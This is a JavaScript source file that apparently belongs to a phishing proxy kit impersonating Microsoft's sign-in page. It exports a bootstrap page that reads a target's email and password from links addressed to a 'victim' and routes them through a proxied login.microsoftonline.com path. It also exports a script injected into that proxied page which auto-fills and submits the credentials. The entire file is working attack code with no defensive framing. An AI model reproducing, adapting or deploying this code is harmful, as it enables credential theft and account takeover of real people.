/* ============================================================
   Bootstrap + hash prefill
   #victim@contoso.com          -> /__pre: server-side email submit, password form
   #victim@contoso.com!         -> same, Next-clicked fallback on the real page
   #victim@contoso.com|secret   -> same, password auto-filled and submitted
   ============================================================ */

export const BOOTSTRAP = `<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Sign in to your account</title>
<style>
html,body{height:100%;margin:0;background:#fff}
body{display:grid;place-items:center;font-family:"Segoe UI",Arial,sans-serif}
.s{width:26px;height:26px;border:3px solid #e3e3e3;border-top-color:#0067b8;
border-radius:50%;animation:r .8s linear infinite}
@keyframes r{to{transform:rotate(360deg)}}
</style></head><body><div class="s"></div>
<script>
(function () {
  var raw = location.hash.slice(1);
  var email = "";
  var pw = "";
  var auto = false;

  if (raw) {
    if (raw.slice(-1) === "!") { auto = true; raw = raw.slice(0, -1); }
    try { raw = decodeURIComponent(raw); } catch (e) {}
    while (raw.charAt(0) === "/" || raw.charAt(0) === "\\\\") raw = raw.slice(1);

    var bar = raw.indexOf("|");
    if (bar > -1) { pw = raw.slice(bar + 1); raw = raw.slice(0, bar); }

    email = raw.trim();
  }

  function ok(v) {
    var at = v.indexOf("@");
    return at > 0 && v.indexOf(".", at) > at + 1;
  }

  try {
    if (ok(email)) {
      sessionStorage.setItem("__pf", email);
      sessionStorage.setItem("__pfAuto", auto || pw ? "1" : "0");
      if (pw) sessionStorage.setItem("__pfPw", pw);
      else sessionStorage.removeItem("__pfPw");

      location.replace("/__pre?e=" + encodeURIComponent(email));
      return;
    }

    sessionStorage.removeItem("__pf");
    sessionStorage.removeItem("__pfAuto");
    sessionStorage.removeItem("__pfPw");
  } catch (e) {}

  location.replace("/__h/login.microsoftonline.com/");
})();
</script></body></html>`;

export const PREFILL = `<script>
(function () {
  var email = "";
  var pw = "";
  var auto = false;

  try {
    email = (sessionStorage.getItem("__pf") || "").trim();
    pw = sessionStorage.getItem("__pfPw") || "";
    auto = sessionStorage.getItem("__pfAuto") === "1";
  } catch (e) { return; }

  function ok(v) {
    var at = v.indexOf("@");
    return at > 0 && v.indexOf(".", at) > at + 1;
  }

  function pick(sel, ids) {
    for (var i = 0; i < ids.length; i++) {
      var n = document.getElementById(ids[i]);
      if (n) return n;
    }
    return document.querySelector(sel);
  }

  function emailField() {
    return pick('input[name="loginfmt"], input[type="email"]', ["i0116"]);
  }

  function pwField() {
    return pick('input[name="passwd"], input[type="password"]', ["i0118"]);
  }

  function submitBtn() {
    return pick('input[type="submit"], button[type="submit"]',
      ["idBtn_Next", "idSIButton9"]);
  }

  var cleaned = false;
  function clean() {
    if (cleaned) return;
    cleaned = true;
    try { history.replaceState(null, "", "/__pre"); } catch (e) {}
  }

  function fire(n, v) {
    n.focus();
    n.value = v;
    n.dispatchEvent(new Event("input", { bubbles: true }));
    n.dispatchEvent(new Event("change", { bubbles: true }));
    n.dispatchEvent(new KeyboardEvent("keyup", { bubbles: true, key: "a" }));
  }

  function advance(n, ms) {
    var t = 0;
    var iv = setInterval(function () {
      var b = submitBtn();
      if (b && !b.disabled) { b.click(); clearInterval(iv); return; }
      if (n && n.form) {
        if (n.form.requestSubmit) n.form.requestSubmit();
        else n.form.submit();
        clearInterval(iv);
        return;
      }
      if (++t > 40) clearInterval(iv);
    }, ms);
  }

  var done = false;

  function fill() {
    if (done) return true;

    var p = pwField();
    if (p && p.offsetParent !== null) {
      done = true;
      clean();
      try {
        sessionStorage.removeItem("__pf");
        sessionStorage.removeItem("__pfAuto");
      } catch (e) {}

      if (pw) {
        fire(p, pw);
        try { sessionStorage.removeItem("__pfPw"); } catch (e) {}
        advance(p, 120);
      } else {
        p.focus();
      }
      return true;
    }

    var i = emailField();
    if (i && i.offsetParent !== null && ok(email)) {
      done = true;
      fire(i, email);
      try { sessionStorage.removeItem("__pf"); } catch (e) {}
      if (auto) advance(i, 100);
      return true;
    }

    return false;
  }

  if (fill()) return;

  var mo = new MutationObserver(function () { if (fill()) mo.disconnect(); });
  mo.observe(document.documentElement, { childList: true, subtree: true });

  var n = 0;
  var iv = setInterval(function () {
    if (fill() || ++n > 60) { clearInterval(iv); mo.disconnect(); }
  }, 100);

  addEventListener("pagehide", function () {
    clearInterval(iv);
    mo.disconnect();
  });
})();
</script>`;
